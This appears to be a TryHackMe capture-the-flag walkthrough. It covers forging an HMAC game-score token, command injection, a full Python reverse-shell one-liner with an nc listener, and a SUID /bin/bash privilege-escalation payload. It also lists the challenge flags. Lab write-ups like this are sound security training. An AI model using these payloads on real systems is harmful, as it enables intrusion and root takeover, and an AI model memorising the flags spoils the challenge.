# The Unwinnable Game - THM Walkthrough

Hello, this is Richi and this is my first write-up/walkthrough for "The unwinnable_game" which is the first sidequest of the TryHackMe's Advent-Of-Cyber 2026.

## Scanning
I use rustscan for scanning:
`rustscan -a *ip-addr* --range 1-65535 -b 5000 -t 2000 -- -sV -sC`

![rustscan results](assets/rustscan_results.png)

## Challenge 1: The Yeti's Game
There is a webserver on port 31337. It hints that we cannot win by playing fairly. Checking the source code:

![if block](assets/if_block.png)

It checks for `data.won`. The outgoing request uses:
`hmacSha256 Hex(SCORE_SECRET, string(total_score))`

The secret is found in the client-side JS: "yeti-loves-round-numbers".

![source code](assets/source_code.png)

On using burp-suite and capturing the request:
![burp req1](assets/burp_req1 1.png)

I forged a token with a fake score of 1000 using the secret.

![hmac2](assets/hmac2.png)

![first flag](assets/first_flag.png)

**Flag 1:** `THM{never_trust_a_client_side_scoreboard}`

## Challenge 2: API & Command Injection
The server gives a JWT. The burp request fetches files in Wareville.

![burp repeater1](assets/burp_repeater1.png)

I checked for SQL injection and found a verbose error:
![sqli check](assets/sqli_check.png)

The server runs `/opt/cipher-stream/recover.sh` with user input. I used command injection:
![Command Injection](assets/Command_Injection.png)

I used a reverse shell:
`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ip-addr>",<port>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'`

Listener: `nc -lvnp **port**`

![listener](assets/listener.png)

![flag 2](assets/flag_2.png)

**Flag 2:** `THM{the_stream_gives_up_its_files}`

## Challenge 3: Lateral Movement
Checking bash history:

![bash history](assets/bash_history.png)

![flag 3](assets/flag_3.png)

**Flag 3:** `THM{the_key_was_hiding_in_the_comments}`

Checking `keygen.py`:
![lateral movement hint](assets/lateral_movement_hint.png)

![flag 4](assets/flag_4.png)

**Flag 4:** `THM{same_recipe_every_time}`

## Challenge 4: Privilege Escalation
Found a README in the operator's directory:
![privEsc hint](assets/privESc_hint.png)

Payload:
`printf '#!/bin/bash\nchmod u+s /bin/bash\n' > /home/operator/maintenance/pwn.sh && chmod +x /home/operator/maintenance/pwn.sh`

Then run: `/bin/bash -p`

![flag 5](assets/flag_5.png)

**Flag 5:** `THM{the_yeti_trusted_too_soon}`
